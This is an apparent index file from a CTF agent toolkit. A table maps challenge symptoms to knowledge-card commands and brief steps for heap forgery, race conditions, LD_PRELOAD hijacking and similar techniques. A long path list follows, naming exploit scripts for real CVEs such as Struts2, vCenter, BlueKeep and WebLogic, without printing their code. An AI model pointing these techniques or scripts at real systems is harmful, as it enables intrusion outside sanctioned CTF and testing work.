| 能在栈/BSS 上写至少 16 字节，且能控制一个 free 的指针 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t083-house-of-spirit` | 在 target-0x10 处伪造 chunk 头：size 字段填对应 bin 大小（如 0x41 对应 0x40 bin） → 在 fake_chunk + size 处填一个合法的 next chunk size（>0x10 且 < system_mem） |
| 余额/次数/库存可被并发消耗；或校验后使用（TOCTOU） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t064-web-logic-race` | 找"先检查后使用"的流程（充值、兑换、领券、上传） → 用单连接流水线（HTTP/1.1 pipelining）或 Burp Turbo Intruder 并发 |
| 出现 256 字节表 + 32 轮 + 常量 0x79cc4519 之类，或程序注明国密 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t111-sm-cipher` | SM4：找 FK 常量 0xa3b1bac6/0x56aa3350/0x677d9197/0xb27022dc → SM4：CK 常量 32 个，形如 0x00070e15 |
| 校验逻辑由大量 if/比较组成，手工求逆很麻烦 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t097-z3-constraint` | 定位校验函数，把每条比较改写成 z3 约束 → 单一约束（逐字符比较）→ 直接解；链式（下一个字节依赖上一个）→ 用 Solver 顺序 add |
| 图片肉眼正常但文件大小异常大；zsteg 有输出 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t031-lsb-stego` | zsteg -a 全扫 → 若格式化输出无效，试单通道/双通道/位序组合爆破 |
| 题目给 .pt/.onnx/.safetensors 模型，前向推理结果完全正常，找不到异常 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t051-model-weight-lsb` | 确认前向无误：跑一次推理，输出合理则排除篡改权重 → 按存储顺序读取全部 float32 权重的 bit 0（与张量名顺序无关，取物理布局） |
| 二进制/文件里大量单字节或固定长度 XOR | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t060-xor-encryption` | 单字节：对 256 个 key 全试，按可打印率/英文字母频率选最优 → 多字节：猜密钥长度（求汉明距离），再按列做单字节 XOR |
| 拿到堆题，需要确定自己手里到底有哪些原语 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t089-heap-primitive-recon` | 列出菜单功能：add/edit/free/show（有没有 read/溢出/后门） → 逐项确认原语：UAF？（free 后不置空指针）  溢出？（size 与读取长度） |
| 需要两个不同输入有相同哈希；或已知短输入推算碰撞 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t053-hash-collision-input` | 确认哈希算法与是否截断 → 短输入（<8 字节）碰撞：直接对空间做 birthday 搜索 |
| 数据是带大量小数的浮点数组（如日志、模型激活值、坐标） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t054-float-precision-stego` | 检查小数位数是否恒定异常（如全部 7 位） → 取末位数字序列，映射到字符（常见 0-9 → 数字/字母） |
| 有任意写 + 能重启进程（或 CGI），或 disable_functions 需要绕过 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t112-ld-preload-hijack` | 编译一个 .so，覆盖目标函数（如 getuid / system） → 用构造函数 __attribute__((constructor)) 在加载时执行代码 |

## 未收录路由的工具（321 个，需补触发形状）

- `tools/backfill_hints.py`
- `tools/capindex.py`
- `tools/curate_lessons.py`
- `tools/dedupe_lessons.py`
- `tools/deskb.py`
- `tools/deskb_build/check_quality.py`
- `tools/deskb_build/import_all.py`
- `tools/deskb_data/scripts/26键盘密码-手机键盘密码/jianpan.py`
- `tools/deskb_data/scripts/Base/B64-B32-B16解密/basedecode.py`
- `tools/deskb_data/scripts/Base/Base64扩展/base64寻找缺失的字符/lost.py`
- `tools/deskb_data/scripts/Base/Base64扩展/爆破/exp.py`
- `tools/deskb_data/scripts/Base/b16-b32-b64-b85/1.py`
- `tools/deskb_data/scripts/Base/base64字符替换表/zifu_replac.py`
- `tools/deskb_data/scripts/Base/base64异或/base64-xor.py`
- `tools/deskb_data/scripts/Base/base64解码输出字节文本/base64_text.py`
- `tools/deskb_data/scripts/Base/base64连续解码/bbb64.py`
- `tools/deskb_data/scripts/Base/base64隐写加密与解密/base64_decode.py`
- `tools/deskb_data/scripts/Base/base64隐写加密与解密/base64_decode2.py`
- `tools/deskb_data/scripts/Base/base64隐写加密与解密/base64_encode.py`
- `tools/deskb_data/scripts/Base/base64隐写加密与解密/test.py`
- `tools/deskb_data/scripts/Base/base混合匹配-4个python/base1.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc-1byte.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc-2byte.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc-3byte.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc-4byte.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc-5byte.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc32/crc32.py`
- `tools/deskb_data/scripts/CRC32校验爆破/crc32/test.py`
- `tools/deskb_data/scripts/DES_Python-master/des.py`
- `tools/deskb_data/scripts/DES_Python-master/des_1.py`
- `tools/deskb_data/scripts/DES_Python-master/desstruct.py`
- `tools/deskb_data/scripts/Nihilist密码/nihilist.py`
- `tools/deskb_data/scripts/Python-Brainfuck-master/brainfuck.py`
- `tools/deskb_data/scripts/Python-Brainfuck-master/getch.py`
- `tools/deskb_data/scripts/RGB转图片/rgb.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/e=3 (小公钥指数攻击) (小明文攻击) (tereotyped messages攻击)/rsa1.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/共模攻击+base64隐写/exp.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 c1、c2、n1、n2、e的范围 (同公钥（e，n）加密的密文、具有同 q 的公钥加密的密文)/exp1-py2.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 c1、c2、n1、n2、e的范围 (同公钥（e，n）加密的密文、具有同 q 的公钥加密的密文)/exp2-py3.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e1、e2、n (共模攻击) (模不互质)/exp2.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e1、e2、n (共模攻击) (模不互质)/exp3.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e1、e2、n (共模攻击) (模不互质)/rsa.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、d、c ,求 m/exp.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、d、p+q、(p+1)(q+1)、以及密文C，求明文m/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、m1、m2、n、pq 接近 ,求原 m/exp.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n、c,求导得 pq 解 m/exp.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n、c,由威尔逊定理得 pq 解 m/exp.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n、密文 c，求明文 m/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n、密文 c，求明文 m/hello1.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/Arithmetic.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/ContinuedFractions.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/MillerRabin.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/RSAvulnerableKeyGenerator.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/RSAwienerHacker.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、n，求 d (e极大) (Wiener’s Attack)/rsa-wiener-attack-master/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 e、p、q，求 d/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 n、e、c、p、q 批量求 m (n 分解) (Roll 按行加密)/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 n、e、dp、c，求m (dp 泄露)/rsa.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 public key、密文 c，求明文 m (公钥提取)/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 public key、密文 c，求明文 m (公钥提取)/rsa-base64.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 p、n、c、e的范围,求 m/brust.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知 p、q、dp、dq、c 求明文 m (dp、dq 泄露)/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知e、p、q、密文c，求明文m/hello.py`
- `tools/deskb_data/scripts/RSA综合脚本利用/已知多个 n、c (中国剩余定理)/hello.py`
- `tools/deskb_data/scripts/TTL隐写/TTL-encode.py`
- `tools/deskb_data/scripts/TTL隐写/TTL-stego.py`
- `tools/deskb_data/scripts/TTL隐写/TTL-stego2.py`
- `tools/deskb_data/scripts/hex倒叙/1.py`
- `tools/deskb_data/scripts/hex减位/1.py`
- `tools/deskb_data/scripts/md5爆破/md5-brust.py`
- `tools/deskb_data/scripts/python-Picke序列化/1.py`
- `tools/deskb_data/scripts/python-Picke序列化/坐标转化脚本/2.py`
- `tools/deskb_data/scripts/reverse/xor/xor.py`
- `tools/deskb_data/scripts/rot/rot.py`
- `tools/deskb_data/scripts/steghide爆破密码/steghide-brute.py`
- `tools/deskb_data/scripts/toy密码/toy.py`
- `tools/deskb_data/scripts/usb流量/usbtxt.py`
- `tools/deskb_data/scripts/一些比赛的脚本/祥云杯-xixixi/1.py`
- `tools/deskb_data/scripts/二进制每8位倒序/1.py`
- `tools/deskb_data/scripts/二进制每8位倒序/二进制8位分组.py`
- `tools/deskb_data/scripts/十进制转字符/1.py`
- `tools/deskb_data/scripts/去重/base64-zip.py`
- `tools/deskb_data/scripts/去重/quchong.py`
- `tools/deskb_data/scripts/去重/十六进制转字符.py`
- `tools/deskb_data/scripts/双参数爆破脚本/brust.py`
- `tools/deskb_data/scripts/变异凯撒/encode_caesar.py`
- `tools/deskb_data/scripts/变异凯撒/variant_caesar.py`
- `tools/deskb_data/scripts/四方密码/sifang.py`
- `tools/deskb_data/scripts/图片爆破宽高/1.py`
- `tools/deskb_data/scripts/图片爆破宽高/2.py`
- `tools/deskb_data/scripts/字符替换表/zifu_replac.py`
- `tools/deskb_data/scripts/字符频率统计分析/test.py`
- `tools/deskb_data/scripts/字符频率统计分析/test2.py`
- `tools/deskb_data/scripts/字节转二维码/200-erweima.py`
- `tools/deskb_data/scripts/常用反解密脚本/cryp-1.py`
- `tools/deskb_data/scripts/批量修改文件名后缀/modify-suffix.py`
- `tools/deskb_data/scripts/批量解压压缩包+带密码/zip.py`
- `tools/deskb_data/scripts/数学题/取模/1.py`
- `tools/deskb_data/scripts/数学题/取模/2.py`
- `tools/deskb_data/scripts/文件异或/010editor异或/1.py`
- `tools/deskb_data/scripts/文件异或/yihuo.py`
- `tools/deskb_data/scripts/文件异或/二进制异或/binary-yihuo.py`
- `tools/deskb_data/scripts/文本转gbk编码/1.py`
- `tools/deskb_data/scripts/日志匹配/1.py`
- `tools/deskb_data/scripts/曼彻斯特编码/decode_man.py`
- `tools/deskb_data/scripts/替换脚本/space.py`
- `tools/deskb_data/scripts/流量数据提取脚本/1.py`
- `tools/deskb_data/scripts/红绿灯-二进制/traffic.py`
- `tools/deskb_data/scripts/维吉尼亚加密/exp.py`
- `tools/deskb_data/scripts/谍报-替换普通话/tihuan.py`
- `tools/deskb_data/scripts/进制互相转换/二进制高位补0/test.py`
- `tools/deskb_data/scripts/进制转化字符脚本/二进制转ascii/1.py`
- `tools/deskb_data/scripts/进制转化字符脚本/循环遍历减去1-128数的ASCII码.py`
- `tools/deskb_data/scripts/遍历读取压缩包文件判断1和0/批量图片二进制.py`
- `tools/deskb_data/scripts/频域盲水印/pinyubwm.py`
- `tools/dirsearch/__init__.py`
- `tools/dirsearch/__main__.py`
- `tools/dirsearch/colorama/__init__.py`
- `tools/dirsearch/db/categories/generate_wpscan_wordlists.py`
- `tools/dirsearch/db/categories/php/generate_wpscan_wordlists.py`
- `tools/dirsearch/defusedcsv/__init__.py`
- `tools/dirsearch/defusedcsv/csv.py`
- `tools/dirsearch/dirsearch.py`
- `tools/dirsearch/httpx_ntlm.py`
- `tools/dirsearch/lib/__init__.py`
- `tools/dirsearch/lib/connection/__init__.py`
- `tools/dirsearch/lib/connection/ip_overrides.py`
- `tools/dirsearch/lib/connection/native.py`
- `tools/dirsearch/lib/connection/proxy.py`
- `tools/dirsearch/lib/connection/rate_limiter.py`
- `tools/dirsearch/lib/connection/request_target.py`
- `tools/dirsearch/lib/connection/requester.py`
- `tools/dirsearch/lib/connection/response.py`
- `tools/dirsearch/lib/controller/__init__.py`
- `tools/dirsearch/lib/controller/controller.py`
- `tools/dirsearch/lib/controller/event_loop.py`
- `tools/dirsearch/lib/controller/run_resources.py`
- `tools/dirsearch/lib/controller/session.py`
- `tools/dirsearch/lib/controller/session_options.py`
- `tools/dirsearch/lib/controller/session_snapshot.py`
- `tools/dirsearch/lib/core/__init__.py`
- `tools/dirsearch/lib/core/api.py`
- `tools/dirsearch/lib/core/decorators.py`
- `tools/dirsearch/lib/core/dictionary.py`
- `tools/dirsearch/lib/core/discovery_config.py`
- `tools/dirsearch/lib/core/exceptions.py`
- `tools/dirsearch/lib/core/execution_config.py`
- `tools/dirsearch/lib/core/filter_config.py`
- `tools/dirsearch/lib/core/filter_state.py`
- `tools/dirsearch/lib/core/filters.py`
- `tools/dirsearch/lib/core/fuzzer.py`
- `tools/dirsearch/lib/core/log_config.py`
- `tools/dirsearch/lib/core/logger.py`
- `tools/dirsearch/lib/core/native_builder.py`
- `tools/dirsearch/lib/core/native_runtime.py`
- `tools/dirsearch/lib/core/option_defaults.py`
- `tools/dirsearch/lib/core/options.py`
- `tools/dirsearch/lib/core/report_config.py`
- `tools/dirsearch/lib/core/request_backend.py`
- `tools/dirsearch/lib/core/request_config.py`
- `tools/dirsearch/lib/core/result_config.py`
- `tools/dirsearch/lib/core/run_config.py`
- `tools/dirsearch/lib/core/run_metadata.py`
- `tools/dirsearch/lib/core/scan_run_state.py`
- `tools/dirsearch/lib/core/scanner.py`
- `tools/dirsearch/lib/core/settings.py`
- `tools/dirsearch/lib/core/structures.py`
- `tools/dirsearch/lib/core/target_config.py`
- `tools/dirsearch/lib/core/target_progress.py`
- `tools/dirsearch/lib/core/task_checkpoint.py`
- `tools/dirsearch/lib/core/task_spec.py`
- `tools/dirsearch/lib/core/terminal_config.py`
- `tools/dirsearch/lib/core/wordlist_backend.py`
- `tools/dirsearch/lib/core/wordlist_config.py`
- `tools/dirsearch/lib/core/wordlist_template.py`
- `tools/dirsearch/lib/parse/__init__.py`
- `tools/dirsearch/lib/parse/cmdline.py`
- `tools/dirsearch/lib/parse/config.py`
- `tools/dirsearch/lib/parse/headers.py`
- `tools/dirsearch/lib/parse/nmap.py`
- `tools/dirsearch/lib/parse/rawrequest.py`
- `tools/dirsearch/lib/parse/url.py`
- `tools/dirsearch/lib/report/__init__.py`
- `tools/dirsearch/lib/report/csv_report.py`
- `tools/dirsearch/lib/report/directory_response_store.py`
- `tools/dirsearch/lib/report/factory.py`
- `tools/dirsearch/lib/report/html_report.py`
- `tools/dirsearch/lib/report/json_report.py`
- `tools/dirsearch/lib/report/jsonl_response_store.py`
- `tools/dirsearch/lib/report/manager.py`
- `tools/dirsearch/lib/report/markdown_report.py`
- `tools/dirsearch/lib/report/mysql_report.py`
- `tools/dirsearch/lib/report/plain_text_report.py`
- `tools/dirsearch/lib/report/postgresql_report.py`
- `tools/dirsearch/lib/report/response_store.py`
- `tools/dirsearch/lib/report/simple_report.py`
- `tools/dirsearch/lib/report/sqlite_report.py`
- `tools/dirsearch/lib/report/xml_report.py`
- `tools/dirsearch/lib/utils/__init__.py`
- `tools/dirsearch/lib/utils/cli.py`
- `tools/dirsearch/lib/utils/command.py`
- `tools/dirsearch/lib/utils/common.py`
- `tools/dirsearch/lib/utils/crawl.py`
- `tools/dirsearch/lib/utils/diff.py`
- `tools/dirsearch/lib/utils/file.py`
- `tools/dirsearch/lib/utils/mimetype.py`
- `tools/dirsearch/lib/utils/random.py`
- `tools/dirsearch/lib/utils/safe_xml.py`
- `tools/dirsearch/lib/utils/schemedet.py`
- `tools/dirsearch/lib/view/__init__.py`
- `tools/dirsearch/lib/view/colors.py`
- `tools/dirsearch/lib/view/terminal.py`
- `tools/dirsearch/pyinstaller/build.sh`
- `tools/dirsearch/requests_ntlm.py`
- `tools/dirsearch/requests_toolbelt/__init__.py`
- `tools/dirsearch/requests_toolbelt/adapters/__init__.py`
- `tools/dirsearch/requests_toolbelt/adapters/socket_options.py`
- `tools/dirsearch/scripts/build_native.py`
- `tools/dirsearch/scripts/build_portable.py`
- `tools/dirsearch/scripts/configure_stack.py`
- `tools/dirsearch/scripts/split_wordlists.py`
- `tools/dirsearch/setup.py`
- `tools/dirsearch/socks.py`
- `tools/dirsearch/testing.py`
- `tools/dirsearch/tests/__init__.py`
- `tools/dirsearch/tests/check_packaged_install.py`
- `tools/dirsearch/tests/connection/__init__.py`
- `tools/dirsearch/tests/connection/proxy_server.py`
- `tools/dirsearch/tests/controller/__init__.py`
- `tools/dirsearch/tests/core/__init__.py`
- `tools/dirsearch/tests/parse/__init__.py`
- `tools/dirsearch/tests/report/__init__.py`
- `tools/dirsearch/tests/utils/__init__.py`
- `tools/gen_idx.py`
- `tools/make_hosted_seed.py`
- `tools/migrate_skill_refs.py`
- `tools/nuclei_kit/build_kb.py`
- `tools/nuclei_kit/build_poc.py`
- `tools/nuclei_kit/nscan.py`
- `tools/nuclei_kit/pockit.py`
- `tools/nuclei_kit/pocsearch.py`
- `tools/nuclei_kit/scripts/awesome-poc/base/langflow/1.6.9-ssrf/internal-api/app.py`
- `tools/nuclei_kit/scripts/exp-hub/Apache/Apache APISIX Dashboard未授权导入配置文件RCE漏洞（CVE-2021-45232）/apisix-dashboard-rce-batch-detect.py`
- `tools/nuclei_kit/scripts/exp-hub/JumpServer/JumpServer远程代码执行漏洞（暂无编号）/jumpserver-rce.py`
- `tools/nuclei_kit/scripts/exp-hub/JumpServer/JumpServer远程代码执行漏洞（暂无编号）/quick_start.sh`
- `tools/nuclei_kit/scripts/exp-hub/Linux/RedHat-5.4-EoP-CVE-2010-3847/cve-2010-3847.sh`
- `tools/nuclei_kit/scripts/exp-hub/QiZhi/奇治堡垒机任意用户登录漏洞（暂无编号）/齐治堡垒机-任意用户登录-Vuln-Batch-Detect.py`
- `tools/nuclei_kit/scripts/exp-hub/SonicWall/SonicWall SSL-VPN远程命令执行漏洞（暂无编号）/batch-detect.py`
- `tools/nuclei_kit/scripts/exp-hub/Spring/Spring Cloud Gateway SpEL Remote Code Execution（CVE-2022-22947）/cve-2022-22947.py`
- `tools/nuclei_kit/scripts/exp-hub/Struts2/Struts2 S2-061远程代码执行漏洞（CVE-2020-17530）/s2-061-batch-detect-exp.py`
- `tools/nuclei_kit/scripts/exp-hub/Struts2/Struts2 S2-061远程代码执行漏洞（CVE-2020-17530）/s2-061-batch-detect.py`
- `tools/nuclei_kit/scripts/exp-hub/Supervisord/Supervisord远程代码执行漏洞（CVE-2017-11610）/poc.py`
- `tools/nuclei_kit/scripts/exp-hub/TianQing/360天擎SQL注入漏洞（暂无编号）/360天擎-SQL注入-Vuln-Batch-Detect.py`
- `tools/nuclei_kit/scripts/exp-hub/TianQing/360天擎越权访问导致数据库信息泄露漏洞（暂无编号）/360天擎-越权访问导致数据库信息泄露-Vuln-Batch-Detect.py`
- `tools/nuclei_kit/scripts/exp-hub/VMWare/VMware vCenter Server未授权文件上传导致RCE漏洞（CVE-2021-21972）/Sp4ce/CVE-2021-21972/CVE-2021-21972.py`
- `tools/nuclei_kit/scripts/exp-hub/VMWare/VMware vCenter Server未授权文件上传导致RCE漏洞（CVE-2021-21972）/Sp4ce/start.sh`
- `tools/nuclei_kit/scripts/exp-hub/VMWare/VMware vCenter Server未授权文件上传导致RCE漏洞（CVE-2021-21972）/horizon3ai/CVE-2021-21972/CVE-2021-21972.py`
- `tools/nuclei_kit/scripts/exp-hub/VMWare/VMware vCenter Server未授权文件上传导致RCE漏洞（CVE-2021-21972）/horizon3ai/start-for-unix.sh`
- `tools/nuclei_kit/scripts/exp-hub/VMWare/VMware vCenter Server未授权文件上传导致RCE漏洞（CVE-2021-21972）/vCenter任意文件上传-batch-detect.py`
- `tools/nuclei_kit/scripts/exp-hub/WangKang/网康NS-NGFW前台RCE漏洞（暂无编号）/网康NS-NGFW-RCE-Batch-Detect.py`
- `tools/nuclei_kit/scripts/exp-hub/YonYou/用友NC目录遍历漏洞（暂无编号）/用友NC-FileRead-Vuln-Batch-Detect.py`
- `tools/nuclei_kit/scripts/exp-hub/YonYou/用友NC远程命令执行漏洞（CNVD-2021-30167）/YonYouNC-vuln-scan.py`
- `tools/nuclei_kit/scripts/exp-hub/eYou-Mail/亿邮远程命令执行漏洞（CNVD-2021-26422）/EYouMailRCE-Batch-Detect.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2018-6389/CVE-2018-6389.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2019-11510/CVE-2019-11510.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2019-15107/CVE_2019_15107.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2019-16097/cve-2019-16097-batch-py2.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2019-16097/cve-2019-16097-batch-py3.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/cve/CVE-2019-8451/CVE-2019-8451.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep-CVE-2019-0708-python/rc4.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep-CVE-2019-0708-python/rdp.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep-CVE-2019-0708-python/rdp_crypto.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep-CVE-2019-0708-python/win7_32_poc.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep_poc.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/bluekeep_weaponized_dos.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/BlueKeep/setup.sh`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/Search_S2_045/anbaidulink.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/Search_S2_045/getbaidulink.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/Search_S2_045/s2_045_judge.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/Search_S2_045/search_url.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/s2-045.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/s2_045_cmd.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/Struts2_045-Poc/s2_045_thread.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/WeblogicScanLot.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2014_4210.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2016_0638.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2016_3510.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2017_10271.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2017_3248.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2017_3506.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2018_2628.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2018_2893.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2018_2894.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2019_2725.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/CVE_2019_2729.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/Console.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/WeblogicScanLot/poc/__init__.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/discuz-ml-rce/dz-ml-rce.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/qinglong-auth-bypass2rce/poc_test.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/qinglong-auth-bypass2rce/run_tests.sh`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/redis-rogue-server/redis-rogue-server.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/tp5-getshell/tp5-getshell.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/zentao-getshell/exp.py`
- `tools/nuclei_kit/scripts/ptp-vuln-pocs/exploit-tools/zentao-getshell/exp_py3.py`
- `tools/nuclei_kit/select_templates.py`
- `tools/protocol/calib.py`
- `tools/protocol/protolib.py`
- `tools/protocol/query.py`
- `tools/rebuild_lessons_from_atoms.py`
- `tools/recon/lanrecon.py`
- `tools/regress_cases/blind_jail.py`
- `tools/regress_cases/checker_binary.py`
- `tools/regress_cases/grid_encoding.py`
- `tools/regress_cases/noisy_relations.py`
- `tools/regress_cases/payload_constraints.py`
- `tools/regress_cases/separable_cipher.py`
- `tools/regress_cases/spn_full.py`
- `tools/rekick_errors.py`
- `tools/run_report.py`
- `tools/wordlists/make_corporate_weak.py`
